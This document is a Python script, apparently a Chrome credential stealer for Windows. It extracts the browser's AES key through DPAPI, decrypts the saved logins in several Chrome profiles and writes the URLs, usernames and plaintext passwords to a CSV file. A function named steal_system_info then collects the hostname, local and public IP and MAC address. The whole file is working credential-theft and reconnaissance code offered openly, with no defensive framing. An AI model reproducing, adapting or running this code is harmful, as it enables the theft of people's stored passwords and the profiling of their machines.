import os
import json
import base64
import win32crypt
from win32crypt import CryptUnprotectData
from Crypto.Cipher import AES

import sqlite3
import csv
import shutil
import platform
import requests
import socket
import re
import uuid


def get_decryption_key():
    try:
        local_state_path = os.path.join(
            os.environ['USERPROFILE'],
            'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Local State'
        )
        with open(local_state_path, 'r', encoding='utf-8') as file:
            local_state = json.load(file)
        encrypted_key_b64 = local_state['os_crypt']['encrypted_key']
        encrypted_key = base64.b64decode(encrypted_key_b64)
        encrypted_key = encrypted_key[5:]
        key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
        print("[SUCCESS] Got AES key:", key.hex())
        return key
    except Exception as e:
        print(f"[ERROR] Could not get AES key: {e}")
        return None


def decrypt_password(password, key):
    try:
        if password.startswith(b'v10') or password.startswith(b'v11') or password.startswith(b'v20'):
            print(f"Password raw bytes: {password!r}, length={len(password)}")
            iv = password[3:15]  # 12 bytes IV
            ciphertext = password[15:-16]
            tag = password[-16:]

            print(f"IV len={len(iv)}: {iv}")
            print(f"Ciphertext len={len(ciphertext)}: {ciphertext}")
            print(f"Tag len={len(tag)}: {tag}")
            print("[DEBUG] Using AES key:", key.hex())
            print(f"[DEBUG] IV={iv.hex()} (len={len(iv)})")
            print(f"[DEBUG] Ciphertext={ciphertext.hex()} (len={len(ciphertext)})")
            print(f"[DEBUG] Tag={tag.hex()} (len={len(tag)})")

            cipher = AES.new(key, AES.MODE_GCM, iv)
            decrypted_pass = cipher.decrypt_and_verify(ciphertext, tag)
            return decrypted_pass.decode("utf-8", errors="ignore")
        else:
            return win32crypt.CryptUnprotectData(password, None, None, None, 0)[1].decode()
    except Exception as e:
        print(f'Error decrypting password: {e}')
        return None


def extract_browser_passwords():
    key = get_decryption_key()
    if key is None:
        return []
    profiles = ['Default', 'Profile 1', 'Profile 2', 'Profile 3', 'Profile 4']
    base_path = os.path.join(os.environ['USERPROFILE'], r'AppData\Local\Google\Chrome\User Data')

    rows_out = []
    for profile in profiles:
        login_db_path = os.path.join(base_path, profile, 'Login Data')
        if not os.path.exists(login_db_path):
            continue

        tmp_db = f'LoginDataTemp_{profile.replace(" ", "_")}.db'
        try:
            shutil.copy2(login_db_path, tmp_db)
            conn = sqlite3.connect(tmp_db)
            cursor = conn.cursor()
            cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
            rows = cursor.fetchall()

            print(f"\n=== {profile} ({len(rows)} entries) ===")
            for origin_url, username, password in rows:
                decrypted_password = decrypt_password(password, key)
                print(f"URL: {origin_url}\nUser: {username}\nPassword:{password}\nDecrypted Password:{decrypted_password}\n")
                if decrypted_password:
                    rows_out.append({
                        'profile': profile,
                        'url': origin_url,
                        'username': username,
                        'password': password,
                        'decrypted password': decrypted_password
                    })
            cursor.close()
            conn.close()
        except Exception as e:
            print(f"[ERROR] {profile}: {e}")
        finally:
            if os.path.exists(tmp_db):
                os.remove(tmp_db)

    if rows_out:
        fieldnames = ['profile', 'url', 'username', 'password', 'decrypted password']
        with open('chrome_login_inventory.csv', 'w', newline='', encoding='utf-8') as f:
            writer = csv.DictWriter(f, fieldnames=fieldnames)
            writer.writeheader()
            writer.writerows(rows_out)
        print(f"\n[SUCCESS] Wrote {len(rows_out)} entries to chrome_login_inventory.csv")
    else:
        print("\n[INFO] No entries found in any profile.")


def steal_system_info():
    try:
        info = {
            'platform': platform.system(),
            'platform-release': platform.release(),
            'platform-version': platform.version(),
            'architecture': platform.machine(),
            'hostname': socket.gethostname(),
            'ip-address': socket.gethostbyname(socket.gethostname()),
            'mac-address': ':'.join(re.findall("..", '%012x' % uuid.getnode())),
            'processor': platform.processor()
        }

        try:
            response = requests.get('https://api.ipify.org?format=json')
            global_ip = response.json().get('ip', 'N/A')
            info['global-ip-address'] = global_ip

        except Exception as e:
            print(f"Error fetching global ip-address.")
            info['global-ip-address'] = 'Could not fetch global ip-address.'

        return info

    except Exception as e:
        print("Error capturing system info")
        return {}


if __name__ == "__main__":
    extract_browser_passwords()

    system_info = steal_system_info()
    print('\nSystem Information: ')
    for key, value in system_info.items():
        print(f'{key} : {value}')
